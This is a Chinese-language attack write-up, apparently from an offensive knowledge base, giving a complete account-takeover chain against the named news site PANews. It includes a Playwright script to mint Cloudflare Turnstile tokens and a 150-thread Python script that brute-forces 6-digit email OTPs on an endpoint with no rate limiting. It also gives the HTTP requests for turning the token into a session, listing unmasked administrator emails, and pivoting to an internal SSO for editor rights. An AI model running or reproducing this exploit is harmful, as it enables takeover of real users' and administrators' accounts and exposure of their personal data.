# PANews universal-api 邮箱 OTP 无频控 → 6 位验证码在线穷举 → 任意已知邮箱账号接管

## 1. 适用面 / 指纹

- 站点：`https://www.panewslab.com/<lang>/login/`，登录方式为「邮箱 + 6 位数字验证码」。
- 数据面：`https://universal-api.panewslab.com`，三个端点串成一条链：
  - `POST /auth/security/otp` —— 发码
  - `POST /auth/security/challenge` —— 校验码，成功返回一次性 `token`
  - `POST /auth/login` —— 用 token 换会话
- 会话载体：请求头 `PA-User-Session: <session>`（不是 Cookie）。
- 人机校验：Cloudflare Turnstile，**只在发码环节**，sitekey=`0x4AAAAAABdhI0YH981KMKd5`，action=`login`。
- 同类目标判型通用：凡是「发码一张票、校验码无票」的双端点设计，优先测校验端是否有失败计数。

## 2. 前置条件

1. 知道目标账号的邮箱地址（公开信息即可；发码侧不校验账号是否存在，未注册邮箱会走「登录即注册」）。
2. 能铸一张 Turnstile 真票（headful Chromium + xvfb，脚本见 §3）。
3. 执行机可直连 universal-api（有系统代理时必须 `trust_env=False` / `curl --noproxy '*'`）。
4. 一把并发请求（150 线程足够打到 220–240 rps）。

## 3. 铸 Turnstile 真票（Playwright，headful）

```python
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    b = p.chromium.launch(headless=False, args=["--no-sandbox"])
    pg = b.new_page()
    pg.goto("https://www.panewslab.com/zh/login/", wait_until="domcontentloaded")
    tok = pg.evaluate("""() => new Promise((res, rej) => {
        const iv = setInterval(() => {
            if (!window.turnstile) return;
            clearInterval(iv);
            window.turnstile.render(document.createElement('div'), {
                sitekey: '0x4AAAAAABdhI0YH981KMKd5',
                action: 'login',
                callback: t => res(t),
                'error-callback': e => rej(String(e)),
            });
            setTimeout(() => window.turnstile.execute(), 300);
        }, 200);
        setTimeout(() => rej('timeout'), 60000);
    })""")
    print(len(tok), tok)
```

运行：`xvfb-run -a -s "-screen 0 1366x800x24" python3 mint_turnstile.py`
实测票长 752 字符；headless_shell 会失败，必须 headful（xvfb 亦可）。

## 4. 发码

```http
POST /auth/security/otp HTTP/2
Host: universal-api.panewslab.com
Content-Type: application/json

{"target":"<known-email>","type":"email","scene":"login","turnstile":"<752字符真票>"}
```

- 成功：`HTTP/2 204`（无 body）。
- 账号不存在也返回 204，无存在性差异 ⇒ 无法据此判断邮箱是否已注册，也不需要先注册。
- 活码有效期实测约 300s（meta/otp 的过期窗口），一个窗口打完就重发。

## 5. 在线穷举（核心）

```python
#!/usr/bin/env python3
# 仅限授权测试。目标端点本身无失败计数/锁定/限速。
import json, random, threading, time, sys
import requests

BASE     = "https://universal-api.panewslab.com"
TARGET   = "someone@example.com"        # 已知/可推导的真实邮箱
TURNSTILE= "<752字符真票>"
CONC     = 150
DURATION = 285                           # 活码 300s，留余量

def send_otp():
    s = requests.Session(); s.trust_env = False
    r = s.post(f"{BASE}/auth/security/otp",
               json={"target": TARGET, "type": "email",
                     "scene": "login", "turnstile": TURNSTILE}, timeout=15)
    print("[otp]", r.status_code, r.text[:200])
    return r.status_code

stop    = threading.Event()
hits    = []
counter = [0]
lock    = threading.Lock()

def worker():
    s = requests.Session(); s.trust_env = False
    while not stop.is_set():
        code = f"{random.randint(0, 999999):06d}"
        try:
            r = s.post(f"{BASE}/auth/security/challenge",
                       json={"target": TARGET, "type": "email",
                             "code": code, "scene": "login"}, timeout=10)
        except Exception:
            continue
        with lock:
            counter[0] += 1
        if r.status_code == 200:
            tok = (r.json() or {}).get("token")
            with lock:
                hits.append((code, tok))
            stop.set()
            return

if __name__ == "__main__":
    assert send_otp() == 204, "发码失败：票过期/被墙/走代理"
    t0 = time.time()
    ths = [threading.Thread(target=worker, daemon=True) for _ in range(CONC)]
    [t.start() for t in ths]
    while time.time() - t0 < DURATION and not stop.is_set():
        time.sleep(1)
    stop.set(); [t.join(timeout=5) for t in ths]
    dt = time.time() - t0
    print(f"[done] {counter[0]} tries / {dt:.2f}s = {counter[0]/dt:.1f} rps")
    if not hits:
        print("[miss] 重发码再开一窗"); sys.exit(2)
    print("[HIT]", hits[0][0], hits[0][1])
```

实测数据：150 并发稳定 221.8 / 222.4 / 238.5 rps；单窗口 64,016、64,126、48,691 次，状态计数 `{"400":48686,"502":4}`，**零 429、零 Retry-After、零锁定**。
6 位码空间 1e6，300s×230rps≈6.9 万次 ≈ 单窗口 6.6% 命中率；实测第 6,729 次即命中（运气好），另一轮第 48,691 次命中。多开 2–3 个窗口命中概率接近 20%+，重复更多次基本必中。

## 6. 用 token 换会话

```http
POST /auth/login HTTP/2
Host: universal-api.panewslab.com
Content-Type: application/json

{"target":"<known-email>","type":"email","scene":"login","token":"<challenge 返回的 token>"}
```

- 成功：`200 {"session":"<uuid>"}`。
- token 是一次性的，换过即失效。

## 7. 验证会话归属与权限

```http
GET /user HTTP/2
Host: universal-api.panewslab.com
PA-User-Session: <session>
```

判据三分法：

| GET /user 回显特征 | 结论 |
|---|---|
| `registeredAt` ≈ 本次登录时刻、`administrator: null` | 该邮箱此前未注册，登录即自动建号 —— 拿到的是一个**新的低权账号**，不算接管 |
| `registeredAt` 远早于本次登录、`administrator` 非 null | **真实预存账号被接管**，此时才成立 |
| 404 / 401 | 会话无效或邮箱拼错 |

进一步定损（仅读，勿写）：
- `GET /users/administrators` —— 实测返回 25 条管理员记录，邮箱**未掩码**，含 4 个 `super-admin`，以及 `content-oper` / `user-admin` 等角色。
- `GET /articles?status=DRAFT&limit=N` —— 管理员可见的草稿、作者、栏目字段。

## 8. 失败 / 假阳性的常见原因

1. **走系统代理**：会拿到边缘页或假 429/假 200。必须 `requests trust_env=False`、`curl --noproxy '*'`。
2. **单线程**：rps 只有个位数，300s 内覆盖不足 → 误判「猜不出来」。并发是必要条件。
3. **票过期**：Turnstile 票与 otp 是一次性绑定，重开窗口必须重新铸票；同一张票二次发码会失败。
4. **活码过期还继续打**：300s 后挑战恒 400，看起来像「接口没漏洞」。检查窗口时长。
5. **headless 铸票**：headless_shell / 无 xvfb 的 Chromium 铸不出票，报 `No available adapters` 一类错误。
6. **少量 502 是正常的**（实测每窗 4 条），不要当成限速；出现**大量 429 或 Retry-After** 才说明目标已补上限速。
7. **看到 400 就以为账号不存在**：该接口不区分账号存在性，错码与未注册邮箱返回同一文案。

## 9. 延伸利用

拿到 PA-User-Session 后可接同靶标已有链路：`GET https://<内部系统>/ssologin?token=<PA-User-Session>` 换签成 editor 角色（见 KB「PANews 低权 PA-User-Session 被内部 SSO ?token= 端点跨系统换签」）；super-admin 会话还能直接读全量管理员名单。因此本条对「网站注入劫持 / 会话劫持」目标是最短的一步到位路径。
